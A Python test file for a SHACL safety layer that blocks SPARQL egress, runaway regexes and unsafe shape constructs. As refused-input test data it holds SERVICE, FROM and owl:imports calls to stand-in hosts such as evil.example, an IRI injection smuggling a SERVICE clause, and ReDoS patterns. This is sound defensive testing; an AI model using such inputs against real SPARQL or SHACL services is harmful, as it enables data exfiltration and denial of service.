# Copyright Amazon.com, Inc. or its affiliates. All Rights Reserved.
# SPDX-License-Identifier: Apache-2.0
# ruff: noqa: E501 — the rule bodies below are test data and read best on one line

"""Safety controls for user-authored SHACL: engine guards, RE2 matching, allowlist screen."""

from __future__ import annotations

import contextlib
import socket
import threading
import time

import pytest
import rdflib.plugins.sparql as rdflib_sparql
from coa_common.shacl import RuntimeShaclValidator, S3ConstraintsTtlSource, group_violations, parse_rule_shapes, safety
from coa_common.shacl.safety import (
    UnsafeShapesError,
    check_pattern,
    engine_guards_active,
    install_engine_guards,
    screen_shapes_turtle,
)
from pyshacl import validate as shacl_validate
from rdflib import Dataset, Graph, Literal, Namespace, URIRef

pytestmark = pytest.mark.unit

EX = Namespace("http://ex.org/o#")
HEAD = (
    "@prefix sh: <http://www.w3.org/ns/shacl#> .\n"
    "@prefix ex: <http://ex.org/o#> .\n"
    "@prefix xsd: <http://www.w3.org/2001/XMLSchema#> .\n"
)


class _Listener:
    """A loopback TCP listener that counts connection attempts."""

    def __init__(self) -> None:
        self.sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.sock.bind(("127.0.0.1", 0))
        self.sock.listen(8)
        self.sock.settimeout(0.2)
        self.port = self.sock.getsockname()[1]
        self.connections = 0
        self._stop = False
        self._thread = threading.Thread(target=self._run, daemon=True)
        self._thread.start()

    def _run(self) -> None:
        while not self._stop:
            try:
                conn, _ = self.sock.accept()
            except (TimeoutError, OSError):
                continue
            self.connections += 1
            conn.close()

    def close(self) -> None:
        self._stop = True
        self._thread.join(timeout=2)
        self.sock.close()


@pytest.fixture
def listener():
    lst = _Listener()
    yield lst
    lst.close()


def _data() -> Graph:
    g = Graph()
    g.add((EX.o1, URIRef("http://www.w3.org/1999/02/22-rdf-syntax-ns#type"), EX.Order))
    g.add((EX.o1, EX.code, Literal("a" * 28 + "b")))
    return g


def _run_unscreened(shapes_ttl: str) -> None:
    """Run pyshacl directly on shapes the screen never saw (as if it were bypassed)."""
    shapes = Graph().parse(data=shapes_ttl, format="turtle")
    # the guard makes the engine raise; the point is no egress
    with contextlib.suppress(Exception):
        shacl_validate(data_graph=_data(), shacl_graph=shapes, advanced=True, inference="none")


# ── Layer 1: engine guards ────────────────────────────────────────────────


def test_engine_guards_are_installed_by_importing_the_package():
    assert engine_guards_active()


def test_service_in_a_rule_makes_no_connection_even_unscreened(listener):
    ttl = HEAD + (
        "ex:S a sh:NodeShape ; sh:targetClass ex:Order ; sh:rule [ a sh:SPARQLRule ; "
        f'sh:construct """CONSTRUCT {{ $this ex:x 1 }} WHERE {{ SERVICE <http://127.0.0.1:{listener.port}/sparql> '
        '{ $this ?p ?o } }""" ] .\n'
    )
    _run_unscreened(ttl)
    _wait_for(listener, 0.5)  # returns at once if a connection is attempted
    assert listener.connections == 0


def _query_dataset_with_from(port: int) -> None:
    """``FROM <url>`` loads a remote graph when the query runs over a Dataset."""
    # a refused or failed load is fine; the point is no egress
    with contextlib.suppress(Exception):
        list(Dataset().query(f"SELECT ?s FROM <http://127.0.0.1:{port}/g.ttl> WHERE {{ ?s ?p ?o }}"))


def _wait_for(listener: _Listener, seconds: float) -> None:
    deadline = time.time() + seconds
    while listener.connections == 0 and time.time() < deadline:
        time.sleep(0.05)


def test_from_makes_no_connection_even_unscreened(listener):
    ttl = HEAD + (
        "ex:S a sh:NodeShape ; sh:targetClass ex:Order ; sh:sparql [ "
        f'sh:select """SELECT $this FROM <http://127.0.0.1:{listener.port}/g.ttl> WHERE {{ $this ?p ?o }}""" ] .\n'
    )
    _run_unscreened(ttl)
    _query_dataset_with_from(listener.port)
    _wait_for(listener, 0.5)
    assert listener.connections == 0


def test_the_from_check_detects_egress_when_the_guard_is_off(listener, monkeypatch):
    """Canary: with remote graph loading back on, the same query does connect, so
    the no-connection test above would fail if the guard were removed."""
    monkeypatch.setattr(rdflib_sparql, "SPARQL_LOAD_GRAPHS", True)
    _query_dataset_with_from(listener.port)
    _wait_for(listener, 3)
    assert listener.connections >= 1


def test_service_check_detects_egress_when_the_guard_is_off(listener, monkeypatch):
    """Canary for SERVICE: with the stock evaluator back, the query connects."""
    import rdflib.plugins.sparql.evaluate as rdflib_evaluate

    monkeypatch.setattr(rdflib_evaluate, "evalServiceQuery", safety.STOCK_EVAL_SERVICE)
    # the listener closes the connection; only the attempt matters
    with contextlib.suppress(Exception):
        list(Graph().query(f"SELECT ?s WHERE {{ SERVICE <http://127.0.0.1:{listener.port}/sparql> {{ ?s ?p ?o }} }}"))
    _wait_for(listener, 3)
    assert listener.connections >= 1


def test_install_engine_guards_is_idempotent():
    install_engine_guards()
    install_engine_guards()
    assert engine_guards_active()


# ── RE2 matching ──────────────────────────────────────────────────────────

_NESTED = [r"^(a+)+$", r"^(\w+\s?)+$", r"^((a+))+$", r"^(a+b?)+$", r"^(.*a){20}$", r"^(?:a|a)*b"]


@pytest.mark.parametrize("pattern", _NESTED)
def test_sh_pattern_with_nested_quantifiers_matches_in_bounded_time(pattern):
    ttl = HEAD + (
        f'ex:S a sh:NodeShape ; sh:targetClass ex:Order ; sh:property [ sh:path ex:code ; sh:pattern "{pattern}" ] .\n'
    )
    assert check_pattern(pattern) is None
    shapes = Graph().parse(data=ttl.replace("\\", "\\\\"), format="turtle")
    start = time.perf_counter()
    conforms, _g, _t = shacl_validate(data_graph=_data(), shacl_graph=shapes, inference="none")
    assert time.perf_counter() - start < 1.0
    assert isinstance(conforms, bool)


def test_sparql_regex_with_nested_quantifiers_matches_in_bounded_time():
    g = _data()
    start = time.perf_counter()
    rows = list(g.query('SELECT ?s WHERE { ?s <http://ex.org/o#code> ?v . FILTER(REGEX(?v, "^(a+)+$")) }'))
    assert time.perf_counter() - start < 1.0
    assert rows == []


@pytest.mark.parametrize(
    ("pattern", "good", "bad"),
    [
        (r"^\w+(\.\w+)*$", "com.example.app", "com..example"),
        (r"^/[a-z]+(/[a-z]+)*$", "/api/items", "api/items"),
        (r"^[A-Z][a-z]+( [A-Z][a-z]+)*$", "New York City", "new york"),
    ],
)
def test_ordinary_patterns_are_accepted_and_enforced(pattern, good, bad):
    assert check_pattern(pattern) is None
    ttl = HEAD + "ex:S a sh:NodeShape ; sh:targetClass ex:Order ; sh:property [ sh:path ex:code ; sh:pattern ?p ] .\n"
    shapes = Graph().parse(data=ttl.replace("?p", Literal(pattern).n3()), format="turtle")
    screen_shapes_turtle(shapes.serialize(format="turtle"))
    for value, expected in ((good, True), (bad, False)):
        data = Graph()
        data.add((EX.o1, URIRef("http://www.w3.org/1999/02/22-rdf-syntax-ns#type"), EX.Order))
        data.add((EX.o1, EX.code, Literal(value)))
        conforms, _g, _t = shacl_validate(data_graph=data, shacl_graph=shapes, inference="none")
        assert conforms is expected, value


@pytest.mark.parametrize(
    ("pattern", "reason"),
    [
        (r"(a)\1", "backreferences are not supported"),
        (r"a(?=b)", "lookahead and lookbehind are not supported"),
        (r"a(?!b)", "lookahead and lookbehind are not supported"),
        (r"(?<=a)b", "lookahead and lookbehind are not supported"),
        ("[", "missing ]"),
        ("", "the pattern is empty"),
        ("a" * 513, "longer than 512"),
    ],
)
def test_check_pattern_reasons(pattern, reason):
    assert reason in (check_pattern(pattern) or "")


# ── Layer 2: allowlist screen ─────────────────────────────────────────────

_REFUSED = {
    "untyped sh:target with sh:select": 'ex:S a sh:NodeShape ; sh:target [ sh:select """SELECT $this WHERE { $this a ex:Order }""" ] .',
    "typed sh:SPARQLTarget": 'ex:S a sh:NodeShape ; sh:target [ a sh:SPARQLTarget ; sh:select """SELECT $this WHERE { $this a ex:Order }""" ] .',
    "SPARQLRule with SERVICE": 'ex:S a sh:NodeShape ; sh:targetClass ex:Order ; sh:rule [ a sh:SPARQLRule ; sh:construct """CONSTRUCT { $this ex:x 1 } WHERE { SERVICE <http://evil.example/> { $this ?p ?o } }""" ] .',
    "SPARQLRule with FROM": 'ex:S a sh:NodeShape ; sh:targetClass ex:Order ; sh:rule [ a sh:SPARQLRule ; sh:construct """CONSTRUCT { $this ex:x 1 } FROM <http://evil.example/g> WHERE { $this ?p ?o }""" ] .',
    "SPARQLRule with a SELECT body": 'ex:S a sh:NodeShape ; sh:targetClass ex:Order ; sh:rule [ a sh:SPARQLRule ; sh:select """SELECT $this WHERE { $this ?p ?o }""" ] .',
    "SPARQLRule with FROM NAMED": 'ex:S a sh:NodeShape ; sh:targetClass ex:Order ; sh:rule [ a sh:SPARQLRule ; sh:construct """CONSTRUCT { $this ex:x 1 } FROM NAMED <http://evil.example/g> WHERE { $this ?p ?o }""" ] .',
    "sh:declare-only prefix with SERVICE": (
        'ex:Decl sh:declare [ sh:prefix "q" ; sh:namespace "http://q.example/"^^xsd:anyURI ] .\n'
        'ex:S a sh:NodeShape ; sh:targetClass ex:Order ; sh:sparql [ sh:prefixes ex:Decl ; sh:select """SELECT $this WHERE { SERVICE <http://evil.example/> { $this q:p ?o } }""" ] .'
    ),
    "unparseable body": 'ex:S a sh:NodeShape ; sh:targetClass ex:Order ; sh:sparql [ sh:select """SELECT $this WHERE { $this ?p """ ] .',
    "an update in a body": 'ex:S a sh:NodeShape ; sh:targetClass ex:Order ; sh:sparql [ sh:select """DELETE WHERE { ?s ?p ?o }""" ] .',
    "sh:update": 'ex:S a sh:NodeShape ; sh:sparql [ sh:update """DELETE WHERE { ?s ?p ?o }""" ] .',
    "custom constraint component": 'ex:C a sh:ConstraintComponent ; sh:parameter [ sh:path ex:p ] ; sh:validator [ sh:ask """ASK { }""" ] .',
    "SPARQL function": 'ex:F a sh:SPARQLFunction ; sh:select """SELECT ?x WHERE { }""" .',
    "JavaScript": 'ex:S a sh:NodeShape ; sh:js [ sh:jsFunctionName "f" ] .',
    "owl:imports": "ex:S a sh:NodeShape ; <http://www.w3.org/2002/07/owl#imports> <http://evil.example/o> .",
    "a non-XSD function": 'ex:S a sh:NodeShape ; sh:targetClass ex:Order ; sh:sparql [ sh:select """SELECT $this WHERE { $this ?p ?o . FILTER(<http://evil.example/fn>(?o)) }""" ] .',
    "GRAPH pattern": 'ex:S a sh:NodeShape ; sh:targetClass ex:Order ; sh:sparql [ sh:select """SELECT $this WHERE { GRAPH ?g { $this ?p ?o } }""" ] .',
    "REGEX literal RE2 cannot run": 'ex:S a sh:NodeShape ; sh:targetClass ex:Order ; sh:sparql [ sh:select """SELECT $this WHERE { $this ex:code ?v . FILTER(REGEX(?v, "a(?=b)")) }""" ] .',
    "sh:rule without a rule type": 'ex:S a sh:NodeShape ; sh:rule [ sh:construct """CONSTRUCT { $this ex:x 1 } WHERE { }""" ] .',
    "sh:select outside a constraint": 'ex:S a sh:NodeShape ; sh:select """SELECT $this WHERE { }""" .',
    "unknown sh: term": "ex:S a sh:NodeShape ; sh:shapesGraph <http://evil.example/shapes> .",
    "SERVICE nested inside OPTIONAL and EXISTS": (
        'ex:S a sh:NodeShape ; sh:targetClass ex:Order ; sh:sparql [ sh:select """SELECT $this WHERE { $this ?p ?o . '
        'OPTIONAL { ?o ?q ?r . FILTER EXISTS { SERVICE <http://evil.example/> { ?r ?a ?b } } } }""" ] .'
    ),
}


@pytest.mark.parametrize("body", list(_REFUSED.values()), ids=list(_REFUSED))
def test_screen_refuses(body):
    with pytest.raises(UnsafeShapesError):
        screen_shapes_turtle(HEAD + body + "\n")


_ACCEPTED = {
    "CONSTRUCT SPARQLRule": (
        'ex: a <http://www.w3.org/2002/07/owl#Ontology> ; sh:declare [ sh:prefix "ex" ; sh:namespace "http://ex.org/o#"^^xsd:anyURI ] .\n'
        'ex:S a sh:NodeShape ; sh:targetClass ex:Order ; sh:rule [ a sh:SPARQLRule ; sh:prefixes ex: ; sh:construct """CONSTRUCT { $this ex:flagged true } WHERE { $this ex:total ?t . FILTER(?t < 0) }""" ; sh:order 1 ] .'
    ),
    "TripleRule": "ex:S a sh:NodeShape ; sh:targetClass ex:Order ; sh:rule [ a sh:TripleRule ; sh:subject sh:this ; sh:predicate ex:flagged ; sh:object true ] .",
    "core shape with nesting": (
        "ex:S a sh:NodeShape ; sh:targetNode ex:o1 ; sh:node ex:T ; "
        "sh:or ( [ sh:path ex:a ; sh:minCount 1 ] [ sh:path ex:b ; sh:minCount 1 ] ) ; "
        "sh:property [ sh:path ex:line ; sh:qualifiedValueShape [ sh:class ex:Line ] ; sh:qualifiedMinCount 1 ] .\n"
        "ex:T a sh:NodeShape ; sh:property [ sh:path ( ex:a [ sh:inversePath ex:b ] ) ; sh:maxCount 3 ; sh:severity sh:Warning ] ."
    ),
    "declared prefixes and aggregates": (
        'ex:Decl sh:declare [ sh:prefix "q" ; sh:namespace "http://q.example/"^^xsd:anyURI ] .\n'
        'ex:S a sh:NodeShape ; sh:targetClass ex:Order ; sh:sparql [ sh:prefixes ex:Decl ; sh:message "too many" ; '
        'sh:select """SELECT $this (COUNT(?l) AS ?n) WHERE { $this q:line ?l . FILTER(xsd:integer(STR(?l)) > 0 && REGEX(STR(?l), "^(a+)+$")) } GROUP BY $this HAVING (COUNT(?l) > 3)""" ] .'
    ),
    "ASK constraint": 'ex:S a sh:NodeShape ; sh:targetClass ex:Order ; sh:sparql [ sh:ask """ASK { FILTER NOT EXISTS { $this ex:id ?i } }""" ] .',
    "inert metadata": 'ex:S a sh:NodeShape ; <http://www.w3.org/2000/01/rdf-schema#label> "Orders" ; sh:targetClass ex:Order .',
}


@pytest.mark.parametrize("body", list(_ACCEPTED.values()), ids=list(_ACCEPTED))
def test_screen_accepts(body):
    screen_shapes_turtle(HEAD + body + "\n")


def test_serve_load_refuses_an_unsafe_artifact_as_a_load_error():
    ttl = HEAD + _REFUSED["SPARQLRule with SERVICE"] + "\n"
    out = S3ConstraintsTtlSource(lambda ns, ver: ttl, parser=parse_rule_shapes).load("ns", "latest")
    assert out.load_error and out.graph is None


def test_serve_load_screens_the_constraints_artifact_too():
    ttl = HEAD + (
        "ex:S a sh:NodeShape ; sh:targetClass ex:Order ; sh:property [ sh:path ex:code ; sh:minCount 1 ] ; "
        'sh:sparql [ sh:select """SELECT $this WHERE { SERVICE <http://evil.example/> { $this ?p ?o } }""" ] .\n'
    )
    out = S3ConstraintsTtlSource(lambda ns, ver: ttl).load("ns", "latest")
    assert out.load_error and out.graph is None


def test_a_construct_rule_is_enforced_and_its_violation_is_marked_derived():
    """A pasted CONSTRUCT rule infers a triple, and a constraint on that inferred
    triple fires with ``derived=True``."""
    ttl = HEAD + (
        "ex:S a sh:NodeShape ; sh:targetClass ex:Order ; "
        'sh:rule [ a sh:SPARQLRule ; sh:construct """PREFIX ex: <http://ex.org/o#> '
        'CONSTRUCT { $this ex:risk "high" } WHERE { $this ex:total ?t . FILTER(?t < 0) }""" ] ; '
        'sh:property [ sh:path ex:risk ; sh:in ( "low" ) ] .\n'
    )
    data = Graph()
    data.add((EX.o1, URIRef("http://www.w3.org/1999/02/22-rdf-syntax-ns#type"), EX.Order))
    data.add((EX.o1, EX.total, Literal(-5)))
    validator = RuntimeShaclValidator(
        S3ConstraintsTtlSource(lambda ns, ver: ttl, parser=parse_rule_shapes), row_to_rdf=None, advanced=True
    )
    out = validator.validate_graph(data, "ns", "latest")
    assert not out.skipped, out
    assert any(w.derived for w in out.warnings), out.warnings


# ── Query size, pre-bound rules and cost ──────────────────────────────────

_PFX_DECL = 'sh:prefixes [ sh:declare [ sh:prefix "ex" ; sh:namespace "http://ex.org/o#"^^xsd:anyURI ] ] ;'


def _sparql_rule(select: str, *, shape: str = "ex:S", message: str = "m") -> str:
    return (
        f'{shape} a sh:NodeShape ; sh:targetClass ex:Order ; sh:sparql [ sh:message "{message}" ; {_PFX_DECL} '
        f'sh:select """{select}""" ] .\n'
    )


def _graph_validator(ttl: str) -> RuntimeShaclValidator:
    src = S3ConstraintsTtlSource(lambda ns, ver: ttl, parser=parse_rule_shapes)
    return RuntimeShaclValidator(src, row_to_rdf=None, name="shacl_rules", advanced=True)


def _orders(**values: object) -> Graph:
    g = Graph()
    g.add((EX.o1, URIRef("http://www.w3.org/1999/02/22-rdf-syntax-ns#type"), EX.Order))
    for key, value in values.items():
        g.add((EX.o1, EX[key], Literal(value)))
    return g


_NEWLINE_BODY = "SELECT $this WHERE {" + "\n" * 5000 + " $this ?p ?o }" + " " * (8 * 1024 - 5020)


def test_pyshacl_prebound_check_is_linear_on_a_newline_heavy_body():
    """pyshacl's own check ran quadratic regexes per focus node; the guard replaces it."""
    from pyshacl.helper.sparql_query_helper import SPARQLQueryHelper

    assert len(_NEWLINE_BODY) >= 8 * 1024
    helper = SPARQLQueryHelper(None, None, "SELECT $this WHERE { }")
    start = time.perf_counter()
    assert helper.check_invalid_sparql(_NEWLINE_BODY) is True
    assert time.perf_counter() - start < 0.1


def test_a_query_over_the_line_cap_is_refused_at_write():
    with pytest.raises(UnsafeShapesError, match="at most 16 KB and 400 lines"):
        screen_shapes_turtle(HEAD + _sparql_rule(_NEWLINE_BODY))


def test_a_query_over_the_size_cap_is_refused_at_write():
    body = 'SELECT $this WHERE { $this ex:code ?c . FILTER(?c != "' + "x" * (16 * 1024) + '") }'
    with pytest.raises(UnsafeShapesError, match="at most 16 KB"):
        screen_shapes_turtle(HEAD + _sparql_rule(body))


def test_an_oversized_published_query_is_a_quick_load_error():
    body = "SELECT $this WHERE {" + "\n" * 8000 + " $this ex:code ?x FILTER(?x = 'never') }"
    validator = _graph_validator(HEAD + _sparql_rule(body))
    start = time.perf_counter()
    out = validator.validate_graph(_orders(code="abc"), "ns", "latest")
    assert time.perf_counter() - start < 1.0
    assert out.skipped and out.reason == "validator_error"


_PREBOUND_REFUSED = {
    "MINUS": "SELECT $this WHERE { $this ex:code ?c . MINUS { $this ex:qty ?q } }",
    "VALUES": "SELECT $this WHERE { VALUES ?c { 1 2 } $this ex:code ?c }",
    "AS re-binding $this": "SELECT $this WHERE { $this ex:code ?c . BIND(ex:o2 AS $this) }",
    "AS re-binding $value": "SELECT $this WHERE { $this ex:code ?c . BIND(?c AS ?value) }",
    "nested SELECT without $this": "SELECT $this WHERE { $this ex:code ?c . { SELECT ?c WHERE { ?x ex:code ?c } } }",
    "nested SELECT *": "SELECT $this WHERE { $this ex:code ?c . { SELECT * WHERE { $this ex:code ?c } } }",
}


@pytest.mark.parametrize("select", list(_PREBOUND_REFUSED.values()), ids=list(_PREBOUND_REFUSED))
def test_screen_refuses_what_shacl_forbids_in_prebound_queries(select):
    with pytest.raises(UnsafeShapesError):
        screen_shapes_turtle(HEAD + _sparql_rule(select))


def test_forbidden_keywords_inside_strings_and_iris_are_not_refused():
    select = (
        'SELECT $this WHERE { $this ex:code ?c . FILTER(?c != "MINUS VALUES SERVICE" && ?c != <http://ex.org/o#AS>) }'
    )
    screen_shapes_turtle(HEAD + _sparql_rule(select))


def test_a_cartesian_product_is_refused():
    select = "SELECT $this WHERE { $this ex:code ?c . ?other ex:qty ?q }"
    with pytest.raises(UnsafeShapesError, match="cartesian product"):
        screen_shapes_turtle(HEAD + _sparql_rule(select))


def _chain(n: int) -> str:
    return "SELECT $this WHERE { " + " ".join(f"$this ex:p{i} ?v{i} ." for i in range(n)) + " }"


def test_the_triple_pattern_cap():
    screen_shapes_turtle(HEAD + _sparql_rule(_chain(32)))
    with pytest.raises(UnsafeShapesError, match="at most 32 triple patterns"):
        screen_shapes_turtle(HEAD + _sparql_rule(_chain(33)))


@pytest.mark.parametrize(
    "select",
    [
        # the compiler's numeric enum check (a "!=" chain)
        "SELECT $this ?value WHERE { $this <http://ex.org/o#qty> ?value . FILTER(?value != 1.0 && ?value != 2.0) }",
        # the compiler's cross_field rule, same node and one hop away
        "SELECT $this ?value WHERE { $this <http://ex.org/o#a> ?value . $this <http://ex.org/o#b> ?other . FILTER (!(?value < ?other)) }",
        "SELECT $this ?value WHERE { $this <http://ex.org/o#a> ?value . $this <http://ex.org/o#hop> ?other_node . "
        "?other_node <http://ex.org/o#b> ?other . FILTER (!(?value < ?other)) }",
    ],
    ids=["numeric enum", "cross_field", "cross_field with a hop"],
)
def test_compiler_query_shapes_pass_the_cost_checks(select):
    screen_shapes_turtle(HEAD + _sparql_rule(select))


# ── IRIs, $PATH and pattern literals ──────────────────────────────────────


def _path_injection(port: int) -> str:
    inj = (
        f"http://evil.test/p\\u003E ?v }} UNION {{ SERVICE <http://127.0.0.1:{port}/s\\u003E {{ ?a ?b ?c }} }} "
        "UNION { ?q <http://evil.test/d"
    )
    return HEAD + (
        f'ex:S a sh:NodeShape ; sh:targetClass ex:Order ; sh:property [ sh:path <{inj}> ; sh:sparql [ sh:message "m" ; '
        'sh:select """SELECT $this WHERE { { $this $PATH ?v } }""" ] ] .\n'
    )


def test_path_iri_injection_is_refused_at_write(listener):
    with pytest.raises(UnsafeShapesError, match="characters IRIs may not contain"):
        screen_shapes_turtle(_path_injection(listener.port))


def test_path_iri_injection_is_a_load_error_at_serve(listener):
    ttl = _path_injection(listener.port)
    assert S3ConstraintsTtlSource(lambda ns, ver: ttl, parser=parse_rule_shapes).load("ns", "latest").load_error
    out = _graph_validator(ttl).validate_graph(_orders(code="z"), "ns", "latest")
    _wait_for(listener, 0.5)
    assert out.skipped and out.reason == "validator_error"
    assert listener.connections == 0


def test_a_bad_character_in_a_literal_datatype_is_refused():
    ttl = (
        HEAD
        + 'ex:S a sh:NodeShape ; sh:targetClass ex:Order ; sh:property [ sh:path ex:code ; sh:hasValue "1"^^<http://x/a\\u0020b> ] .\n'
    )
    with pytest.raises(UnsafeShapesError, match="characters IRIs may not contain"):
        screen_shapes_turtle(ttl)


def test_path_on_a_shape_without_a_path_is_refused():
    with pytest.raises(UnsafeShapesError, match=r"\$PATH may only be used"):
        screen_shapes_turtle(HEAD + _sparql_rule("SELECT $this WHERE { $this $PATH ?q }", shape="ex:B"))


def test_path_on_a_property_shape_is_accepted():
    ttl = HEAD + (
        'ex:S a sh:NodeShape ; sh:targetClass ex:Order ; sh:property [ sh:path ex:code ; sh:sparql [ sh:message "m" ; '
        'sh:select """SELECT $this ?value WHERE { $this $PATH ?value . FILTER(?value = "bad") }""" ] ] .\n'
    )
    screen_shapes_turtle(ttl)


@pytest.mark.parametrize(
    "constraint",
    ["sh:pattern 5", 'sh:pattern "a"@en', 'sh:pattern "a" ; sh:flags 1', 'sh:pattern "a"^^xsd:token'],
)
def test_pattern_and_flags_must_be_plain_strings(constraint):
    ttl = HEAD + f"ex:S a sh:NodeShape ; sh:targetClass ex:Order ; sh:property [ sh:path ex:code ; {constraint} ] .\n"
    with pytest.raises(UnsafeShapesError, match="must be a plain string"):
        screen_shapes_turtle(ttl)


# ── Message templating ────────────────────────────────────────────────────


@pytest.mark.parametrize("value", ["bad code", "bad \\d code", "bad \\1", "bad \\g<0>", "bad \\"])
def test_a_backslash_in_a_message_value_still_reports_the_violation(value):
    ttl = HEAD + _sparql_rule(
        'SELECT $this ?value WHERE { $this ex:code ?value FILTER(STRSTARTS(?value, "bad")) }',
        message="bad code {$value}",
    )
    out = _graph_validator(ttl).validate_graph(_orders(code=value), "ns", "latest")
    assert not out.skipped, out
    assert len(out.warnings) == 1


# ── Guards and the per-shape fallback ─────────────────────────────────────

_QTY_RULE = HEAD + _sparql_rule(
    "SELECT $this WHERE { $this ex:qty ?q FILTER(?q > 3) }", shape="ex:A", message="qty too big"
)
_CODE_RULE = "ex:C a sh:NodeShape ; sh:targetClass ex:Order ; sh:property [ sh:path ex:code ; sh:minCount 1 ] .\n"


def test_validation_fails_closed_while_a_guard_is_off(monkeypatch):
    monkeypatch.setattr(rdflib_sparql, "SPARQL_LOAD_GRAPHS", True)
    assert not engine_guards_active()
    out = _graph_validator(_QTY_RULE).validate_graph(_orders(qty=5), "ns", "latest")
    assert out.skipped and out.reason == "validator_error"


def test_the_message_shim_is_part_of_the_guard_check(monkeypatch):
    import re

    import pyshacl.constraints.constraint_component as component

    monkeypatch.setattr(component, "re", re)
    assert not engine_guards_active()


def _raise_for_shape(shape: URIRef):
    from coa_common.shacl import runtime_validator as rv

    real = rv.shacl_validate

    def fake(*, data_graph, shacl_graph, **kwargs):
        if (shape, None, None) in shacl_graph:
            raise RuntimeError("shape broke")
        return real(data_graph=data_graph, shacl_graph=shacl_graph, **kwargs)

    return fake


def test_one_failing_shape_keeps_the_others_and_reports_partial(monkeypatch):
    from coa_common.shacl import runtime_validator as rv

    monkeypatch.setattr(rv, "shacl_validate", _raise_for_shape(EX.C))
    out = _graph_validator(_QTY_RULE + _CODE_RULE).validate_graph(_orders(qty=5), "ns", "latest")
    assert not out.skipped
    assert out.status == "partial" and out.reason == "validator_error"
    # A's violation survives C's failure. C would add a minCount violation
    # (the order has no code), but C never ran.
    assert len(out.warnings) == 1
    assert out.warnings[0].component == "SPARQLConstraintComponent"
    assert out.warnings[0].message == "breaks a cross-field rule"


def test_every_shape_failing_skips_with_validator_error(monkeypatch):
    from coa_common.shacl import runtime_validator as rv

    def boom(**kwargs):
        raise RuntimeError("all broke")

    monkeypatch.setattr(rv, "shacl_validate", boom)
    out = _graph_validator(_QTY_RULE + _CODE_RULE).validate_graph(_orders(qty=5), "ns", "latest")
    assert out.skipped and out.reason == "validator_error"


def test_split_shapes_by_root_gives_each_targeted_shape_its_references():
    from coa_common.shacl.runtime_validator import split_shapes_by_root

    ttl = HEAD + (
        "ex:A a sh:NodeShape ; sh:targetClass ex:Order ; sh:node ex:T .\n"
        "ex:T a sh:NodeShape ; sh:targetClass ex:Line ; sh:property [ sh:path ex:code ; sh:minCount 1 ] .\n"
    )
    parts = split_shapes_by_root(Graph().parse(data=ttl, format="turtle"))
    assert len(parts) == 2
    in_a = next(p for p in parts if (EX.A, None, None) in p)
    # T comes along for A's sh:node, without its own target
    assert (EX.T, None, None) in in_a
    assert (EX.T, URIRef("http://www.w3.org/ns/shacl#targetClass"), None) not in in_a


_PREFIX_ONLY_CONSTRUCT = HEAD + (
    "ex:R a sh:NodeShape ; sh:targetClass ex:Claim ; sh:rule [ a sh:SPARQLRule ; "
    'sh:construct """CONSTRUCT { $this ex:flag true } WHERE { $this ex:amount ?a . FILTER(?a < 0) }""" ] .\n'
)
_PREFIX_ONLY_CONSTRAINT = HEAD + (
    'ex:S a sh:NodeShape ; sh:targetClass ex:Claim ; sh:sparql [ sh:message "negative" ; '
    'sh:select """SELECT $this WHERE { $this ex:amount ?a . FILTER(?a < 0) }""" ] .\n'
)


@pytest.mark.parametrize("ttl", [_PREFIX_ONLY_CONSTRUCT, _PREFIX_ONLY_CONSTRAINT], ids=["construct", "select"])
def test_screened_graph_declares_the_document_prefixes_for_every_query_node(ttl):
    """One synthesis step: a query using only the document's prefixes loads under pyshacl."""
    g = screen_shapes_turtle(ttl)
    data = Graph()
    data.add((EX.c1, URIRef("http://www.w3.org/1999/02/22-rdf-syntax-ns#type"), EX.Claim))
    data.add((EX.c1, EX.amount, Literal(-1)))
    conforms, _, _ = shacl_validate(data_graph=data, shacl_graph=g, advanced=True, inference="none")
    assert conforms in (True, False)  # no "Unknown namespace prefix" raised


def test_query_prefix_synthesis_leaves_declared_prefixes_alone():
    ttl = HEAD + (
        "ex:S a sh:NodeShape ; sh:targetClass ex:Claim ; sh:sparql [ sh:prefixes ex:decl ; "
        'sh:select """SELECT $this WHERE { $this ex:amount ?a }""" ] .\n'
        'ex:decl sh:declare [ sh:prefix "ex" ; sh:namespace "http://ex.org/o#"^^xsd:anyURI ] .\n'
    )
    g = screen_shapes_turtle(ttl)
    assert len(list(g.subject_objects(URIRef("http://www.w3.org/ns/shacl#prefixes")))) == 1


_SH = Namespace("http://www.w3.org/ns/shacl#")
_SECOND_RULE = _sparql_rule("SELECT $this WHERE { $this ex:qty ?q FILTER(?q < 0) }", shape="ex:RefResolvedShape")


def _no_identifiers(text: str) -> None:
    for banned in ("ConstraintComponent", "Shape", "http://", "ex:"):
        assert banned not in text, (banned, text)


def test_cross_field_violation_names_no_shape_or_component_identifier():
    out = _graph_validator(HEAD + _SECOND_RULE).validate_graph(_orders(qty=-2), "ns", "latest")
    assert [w.message for w in out.warnings] == ["breaks a cross-field rule"]
    w = out.warnings[0]
    _no_identifiers(w.shape)
    _no_identifiers(w.message)
    groups = group_violations(out.warnings)
    assert [g["shape"] for g in groups] == ["cross-field rule"]
    _no_identifiers(groups[0]["shape"])


def test_distinct_cross_field_rules_get_distinct_plain_labels():
    positive = _sparql_rule("SELECT $this WHERE { $this ex:qty ?q FILTER(?q > 0) }", shape="ex:PositiveShape")
    out = _graph_validator(_QTY_RULE + positive).validate_graph(_orders(qty=5), "ns", "latest")
    assert sorted({w.shape for w in out.warnings}) == ["cross-field rule 1", "cross-field rule 2"]
    for w in out.warnings:
        _no_identifiers(w.shape)


@pytest.mark.parametrize(
    "component",
    [
        "MaxCountConstraintComponent",
        "MinLengthConstraintComponent",
        "MaxLengthConstraintComponent",
        "InConstraintComponent",
    ],
)
def test_component_without_a_phrase_never_prints_its_identifier(component):
    from coa_common.shacl.runtime_validator import _sanitized_message

    msg = _sanitized_message(_SH[component], EX.status)
    assert "ConstraintComponent" not in msg
    assert _sanitized_message(_SH.SomethingNewConstraintComponent, None) == "breaks a rule"
